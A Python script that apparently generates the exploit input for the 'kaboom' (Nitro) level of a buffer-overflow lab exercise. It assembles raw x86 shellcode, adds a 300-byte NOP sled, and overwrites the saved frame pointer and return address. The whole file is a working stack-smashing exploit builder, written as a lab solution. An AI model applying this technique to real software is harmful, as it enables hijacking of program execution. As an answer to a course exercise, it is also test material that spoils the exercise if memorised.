#!/usr/bin/env python3
"""Build the Nitro-mode payload for the kaboom level."""

from __future__ import annotations

import argparse
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "tools"))

from payload_common import (
    DEFAULT_COOKIE,
    NITRO_OFFSET_TO_SAVED_EBP,
    NITRO_TARGET,
    TESTN_RETURN,
    fill_to,
    little_endian,
    parse_integer,
    push,
    write_hex,
)


parser = argparse.ArgumentParser()
parser.add_argument("--cookie", type=parse_integer, default=DEFAULT_COOKIE)
parser.add_argument("--nitro-target", type=parse_integer, default=NITRO_TARGET)
parser.add_argument("--output", type=pathlib.Path, default=pathlib.Path("build/t06-kaboom.hex"))
args = parser.parse_args()

code = (
    b"\x8d\x6c\x24\x28"
    + b"\xb8"
    + little_endian(args.cookie)
    + push(TESTN_RETURN)
    + b"\xc3"
)
payload = b"\x90" * 300
payload += code
payload = fill_to(payload, NITRO_OFFSET_TO_SAVED_EBP)
payload += little_endian(0)
payload += little_endian(args.nitro_target)
write_hex(args.output, payload)
